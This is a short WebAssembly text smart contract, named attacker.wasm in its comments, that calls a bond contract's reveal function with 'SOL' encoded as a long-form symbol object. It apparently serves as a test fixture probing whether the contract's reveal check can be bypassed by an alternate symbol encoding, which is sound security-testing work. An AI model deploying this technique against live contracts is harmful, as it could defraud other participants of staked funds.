;; One function, go(bond, owner, n, up, salt): makes "SOL" as a symbol object, the long form of a name, and calls bond.reveal with it.
;; attacker.wasm is this file through binaryen: wasm-as --mvp-features, then the section every contract carries with the protocol version.
(module
 (import "b" "j" (func $sym (param i64 i64) (result i64)))
 (import "v" "g" (func $vec (param i64 i64) (result i64)))
 (import "d" "_" (func $call (param i64 i64 i64) (result i64)))
 (memory (export "memory") 1)
 (data (i32.const 100) "SOL")
 (func (export "go") (param $bond i64) (param $owner i64) (param $n i64) (param $up i64) (param $salt i64) (result i64)
  (i64.store (i32.const 0) (local.get $owner))
  (i64.store (i32.const 8) (local.get $n))
  (i64.store (i32.const 16) (call $sym (i64.const 429496729604) (i64.const 12884901892)))
  (i64.store (i32.const 24) (local.get $up))
  (i64.store (i32.const 32) (local.get $salt))
  (call $call (local.get $bond) (i64.const 15302677606670) (call $vec (i64.const 4) (i64.const 21474836484)))))
